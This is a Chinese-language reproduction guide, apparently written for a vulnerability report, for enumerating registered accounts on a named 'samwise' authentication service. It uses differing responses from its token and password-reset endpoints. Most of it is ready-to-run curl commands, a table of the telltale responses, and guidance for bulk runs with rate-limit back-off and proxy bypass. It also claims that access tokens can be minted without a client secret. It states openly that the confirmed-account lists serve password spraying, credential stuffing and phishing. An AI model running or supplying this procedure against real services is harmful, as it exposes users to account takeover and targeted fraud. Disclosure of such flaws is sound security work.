# samwise 认证接口·匿名账号存在性枚举

## 一句话
对 `/v2/token`（password grant）和 `/v2/reset_password` 各发一发不带任何凭据的请求，
「账号存在」与「账号不存在」返回不同的状态码 + 不同错误体，即可批量判定 email / 手机号是否注册。

## 前置条件
- HTTPS 可达目标 samwise 认证域（本例 `auth.nextdoor-test.com`；同类产品常见 `auth.* / id.* / *.test` 子域）。
- 无需账号、无需 Cookie、无需 CSRF、无需有效 client secret。
- `client_id` 用目标前端使用的公开客户端 id（本例 `NEXTDOOR-WEB`，从前端 JS / 登录跳转 URL 里能拿到；换目标就换 id）。
- 本机有 TUN / 全局代理时 curl 加 `--noproxy '*'`（必要时 `--resolve` 钉真实 A 记录），否则易拿到代理层的假 404 而误判。
- 请求间隔 2–5s；连续约 10 发后触发 `429 too_many_requests`。

## 判据表（这是本漏洞的全部价值）

| 接口 | Content-Type | 账号**存在** | 账号**不存在** |
|---|---|---|---|
| `POST /v2/token` | `application/x-www-form-urlencoded` | `400` `{"error":"invalid_grant","error_description":"Either your username or password is incorrect."}` | `404` `{"error":"not_found","error_description":"Email or phone number not found."}` |
| `POST /v2/reset_password` | `application/vnd.samwise/password/reset.v1+json` | `400` `{"error":"invalid_request","error_description":"Invalid request"}` | `404` `{"error":"not_found","error_description":"User not found."}` |

两条是**独立通道**，互为交叉验证：只用一条可能被单个接口的灰度/白名单误导。

## 复现步骤

### 0) 阴性基线（必须先做）
先用一个**确定不存在**的随机标识，确认拿到 404 分支：

```bash
HOST=auth.nextdoor-test.com
ID=zzz_nouser_$(date +%s)@example.com

curl.exe -sS -D - --noproxy '*' -X POST "https://$HOST/v2/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=password' --data-urlencode 'client_id=NEXTDOOR-WEB' \
  --data-urlencode "username=$ID" --data-urlencode 'password=WrongPass123' \
  --data-urlencode 'scope=openid'
# 期望 404 {"error":"not_found","error_description":"Email or phone number not found."}
```

### 1) 通道 A：password grant 存在性判定
只改 `username`，口令保持一个固定错误值（别用真口令，避免被记成撞库）：

```bash
curl.exe -sS -D - --noproxy '*' -X POST "https://$HOST/v2/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=password' --data-urlencode 'client_id=NEXTDOOR-WEB' \
  --data-urlencode 'username=support@nextdoor.com' \
  --data-urlencode 'password=WrongPass123' --data-urlencode 'scope=openid'
# 400 {"error":"invalid_grant",...} => 账号存在（已走到口令校验分支）
# 404 {"error":"not_found",...}     => 账号不存在
```

### 2) 通道 B：reset_password 存在性判定
注意 `Content-Type` 必须是 samwise 自定义媒体类型，写成 `application/json` 会先被框架挡掉：

```bash
curl.exe -sS -D - --noproxy '*' -X POST "https://$HOST/v2/reset_password" \
  -H 'Content-Type: application/vnd.samwise/password/reset.v1+json' \
  -d '{"email":"support@nextdoor.com","client_id":"NEXTDOOR-WEB","redirect_uri":"https://<站内已注册的 redirect 域>/"}'
# 400 {"error":"invalid_request","error_description":"Invalid request"} => 存在
# 404 {"error":"not_found","error_description":"User not found."}     => 不存在
```

`redirect_uri` 要填该 client 已注册的回调域（从登录流程/前端跳转里取），乱填会先报 redirect 相关错误，
那属于第三种分支，不能当存在性判据。

### 3) 批量
按 2–5s 间隔跑，命中 `429 too_many_requests` 就退避重试，**429 那一发不计入结论**。
账号标识同时接受 email 与 E.164 手机号（如 `+14155551234`），大小写不敏感。

## 附带观察（同一轮里撞到的，复现时需自行确认原始响应）
- `POST /v2/reset_password` 发送空 body `{}` → `500`，响应体回显 `DynamoDB ValidationException`
  （`Condition parameter type does not match schema type`）+ request id，可作后端实现指纹与错误处理缺失证据。
- 同一 `/v2/token` 端点据记录可用 `grant_type=client_credentials&client_id=NEXTDOOR-WEB&scope=openid`
  免 secret 铸出 RS256 access_token（说明该公开 client 未限制 grant 类型）；该发未在证据块中留存原始响应，
  复用前请自己打一发确认，**不要把 token 直接用于越权读数据**，先确权。

## 失效 / 常见误判原因
- 两发都返回完全相同的状态码与错误体 → 结论不成立（已修复或前面有统一网关）。
- 拿到的是 CDN / WAF 的 404 页面（HTML、有 `Server: cloudfront/nginx` 等），不是应用 JSON → 打偏了，钉 Host/SNI 或换回源。
- `Content-Type` 不对（尤其 reset_password）→ 永远 400/415，看不出差分。
- `client_id` 缺失或错误 → 返回 `invalid_client` 类错误，与存在性无关。
- 只测了一条通道就下结论 → 两个接口可能分属不同版本/灰度，必须交叉验证。
- 拿 429 当「不存在」→ 假阴性。

## 影响面与后续
只泄露「该标识是否注册在库中」，不直接回吐手机号/邮箱明文；价值在于把候选号码表压缩成
「确认存在的账号名单」，供口令喷洒、凭据填充、钓鱼与社工二次利用。报告时按 user enumeration /
CWE-204 归类，不要夸大成批量拖取用户资料。